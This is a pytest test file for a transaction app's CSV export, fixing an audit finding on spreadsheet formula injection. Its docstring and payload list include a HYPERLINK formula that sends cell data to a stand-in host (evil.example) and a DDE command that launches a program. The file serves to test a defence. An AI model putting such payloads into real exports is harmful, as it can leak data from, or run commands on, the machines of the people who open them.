"""
Audit finding #5: CSV formula injection.

Exported names were written to the CSV as-is. A transaction named
=HYPERLINK("http://evil.example","Click") or =cmd|' /C calc'!A0 becomes a
live formula when the export is opened in Excel or Google Sheets, which can
leak data or prompt the user into running something. Cells that start with
a formula character are now prefixed with ' so spreadsheets show them as text.
"""
import csv
import io

import pytest

PAYLOADS = [
    '=HYPERLINK("http://evil.example/?leak="&A1,"Click")',
    "+1+cmd|' /C calc'!A0",
    "-2+3",
    "@SUM(1+1)",
    "\t=1+1",
    "\r=1+1",
]


def _export_names(client, headers):
    text = client.get("/api/transactions/export", headers=headers).get_data(as_text=True)
    return [row["name"] for row in csv.DictReader(io.StringIO(text))]


@pytest.mark.parametrize("payload", PAYLOADS)
def test_export_neutralises_formulas(client, auth, payload):
    res = client.post("/api/transactions", json={"type": "income", "name": payload, "amount": 5}, headers=auth)
    assert res.status_code == 201
    [name] = _export_names(client, auth)
    assert name.startswith("'"), name
    assert name[1:] == payload.strip() or name[1:] == payload


def test_normal_names_are_unchanged(client, auth):
    client.post("/api/transactions", json={"type": "income", "name": "Paycheck", "amount": 5}, headers=auth)
    assert _export_names(client, auth) == ["Paycheck"]


def test_export_then_import_round_trips(client, auth):
    client.post("/api/transactions", json={"type": "income", "name": "=1+1", "amount": 5}, headers=auth)
    exported = client.get("/api/transactions/export", headers=auth).get_data()
    data = {"file": (io.BytesIO(exported), "export.csv")}
    res = client.post("/api/transactions/import", data=data, headers=auth, content_type="multipart/form-data")
    assert res.get_json()["created"] == 1
    names = [t["name"] for t in client.get("/api/transactions", headers=auth).get_json()]
    assert names == ["=1+1", "=1+1"], "the protective ' must not pile up on re-import"
